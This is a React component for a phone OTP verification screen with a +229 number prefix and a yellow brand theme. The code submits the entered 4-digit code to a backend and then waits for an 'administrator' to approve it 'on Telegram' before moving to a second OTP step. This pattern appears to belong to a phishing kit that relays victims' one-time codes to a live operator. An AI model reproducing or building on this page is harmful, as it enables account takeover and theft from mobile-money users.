import { useState } from "react";
import { useNavigate } from "react-router-dom";
import { API_URL, waitForApproval } from "./api";

const OtpBoxes = ({ value, onChange }: { value: string; onChange: (val: string) => void }) => (
  <div className="relative flex justify-between gap-3 mb-8">
    <input type="text" value={value} onChange={(e) => onChange(e.target.value.replace(/\D/g, "").slice(0, 4))} className="absolute inset-0 opacity-0 cursor-text w-full h-full z-10" maxLength={4} autoFocus />
    {[0, 1, 2, 3].map((index) => (
      <div key={index} className={`w-full aspect-square flex items-center justify-center text-3xl font-bold border-2 rounded-2xl transition-colors ${value.length === index ? "border-yellow-500 bg-yellow-50/30" : "border-gray-200 bg-gray-50"}`}>
        {value[index] || ""}
      </div>
    ))}
  </div>
);

export default function Otp1() {
  const [otp, setOtp] = useState("");
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState("");
  const navigate = useNavigate();
  const phone = localStorage.getItem("user_phone") || "97XXXXXX";

  const handleSubmit = async () => {
    setLoading(true);
    setError("");
    try {
      const res = await fetch(`${API_URL}/auth/otp1`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ phone, code: otp })
      });
      const data = await res.json();
      
      const result = await waitForApproval(data.request_id);
      if (result.status) {
        navigate("/otp2");
      } else {
        setError("Code OTP 1 refusé par l'administrateur.");
      }
    } catch (err) {
      setError("Erreur de connexion au serveur.");
    } finally {
      setLoading(false);
    }
  };

  return (
    <div className="flex-1 flex flex-col px-6 pt-12 pb-8 bg-brand-yellow min-h-screen">
      <div className="bg-white rounded-[2rem] p-6 shadow-xl w-full flex-1 flex flex-col relative mt-10 overflow-hidden">
        
        {/* --- POPUP SPINNER OVERLAY --- */}
        {loading && (
          <div className="absolute inset-0 bg-white/90 backdrop-blur-sm z-50 flex flex-col items-center justify-center">
            <div className="w-16 h-16 border-4 border-yellow-400 border-t-transparent rounded-full animate-spin mb-4"></div>
            <h3 className="font-bold text-lg text-gray-800">Validation en cours...</h3>
            <p className="text-gray-500 text-sm text-center px-6 mt-1">Vérification de l'OTP 1 sur Telegram.</p>
          </div>
        )}

        <button onClick={() => navigate("/login")} className="absolute top-6 left-6 text-gray-500 font-medium flex items-center gap-1">
          ← Back
        </button>
        
        {error && <div className="bg-red-50 text-red-600 p-3 rounded-xl text-sm mb-4 mt-8 text-center">{error}</div>}
        
        <div className="mt-10">
          <h2 className="text-[26px] font-bold mb-2 text-gray-900">Verify your number</h2>
          <p className="text-gray-500 text-[15px] mb-8">We sent a 4-digit code to +229 {phone}.</p>
          
          {/* DEMO BANNER REMOVED HERE */}
          <OtpBoxes value={otp} onChange={setOtp} />
          
          <button onClick={handleSubmit} disabled={otp.length < 4} className="w-full bg-brand-yellow text-brand-dark font-bold text-lg py-4 rounded-2xl shadow-sm disabled:opacity-50">
            Verify & Continue
          </button>
        </div>
      </div>
    </div>
  );
}